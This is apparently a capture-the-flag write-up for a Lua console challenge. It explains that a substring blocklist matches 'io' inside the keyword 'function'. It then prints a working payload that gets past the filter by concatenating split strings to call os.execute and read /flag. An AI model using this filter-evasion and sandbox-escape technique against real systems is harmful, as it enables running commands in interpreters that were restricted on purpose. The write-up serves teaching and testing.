# paperdesk lua console

Misc, hard, 500 pts. The last of the four console challenges (after JS, python, ruby).

Flag: `rectf26{63d982a7b8d0dbc39bbe416b17044660}`

## What it is

A Lua console over nc, one expression per connection, with dangerous globals stripped out and a text filter in front and the flag's at `/flag`.

```
paperdesk lua console 0.4 (Lua 5.4)
```

Sending `test` gives a syntax error so it runs your input as a Lua statement (a bare name isn't a valid statement in Lua) and not wrapped in a return.

## The trap that got me

My first attempt was to rebuild `io` through the debug registry inside an anonymous function, with everything built from `string.char` so there was no literal `io` anywhere in what I typed. But I still got:

```
blocked: io is not allowed
```

Took me a bit to figure out why because I never typed `io`. Turns out the keyword `function` contains the substring `io` (f-u-n-c-t-io-n). The filter is a dumb substring match so it flagged `function` and it had nothing to do with actually accessing io. The same trap would hit `position` and `condition` and so on.

So the fix is, don't use `function` at all. Just write flat statements separated by `;` since the console takes multi-statement lines fine so I don't need a wrapper.

## The bypass

Once I knew that, it's the same as the other consoles since you split every banned word:

- `os` -> `("o".."s")`, reached via `_G[("o".."s")]`
- `execute` -> built letter by letter
- `cat` -> `tac` (real binary, reverses line order, same output for a one-line flag)
- `flag` -> `"fl".."ag"`
- and no `function` keyword

## Payload

```lua
_G[("o".."s")][("e".."x".."e".."c".."u".."t".."e")](("t".."ac /fl".."ag"))
```

which is just `os.execute("tac /flag")` built so none of the banned substrings show up.

```
> _G[("o".."s")][("e".."x".."e".."c".."u".."t".."e")](("t".."ac /fl".."ag"))
rectf26{63d982a7b8d0dbc39bbe416b17044660}
```

os was reachable straight off `_G` once the filter was happy so I didn't even need the debug registry stuff I started with.

Flag: `rectf26{63d982a7b8d0dbc39bbe416b17044660}`

## Notes

The big thing here was realising the block was on `function` containing `io` and not on anything I meant to do. When a block makes no sense, check if the banned word is hiding inside an innocent keyword.
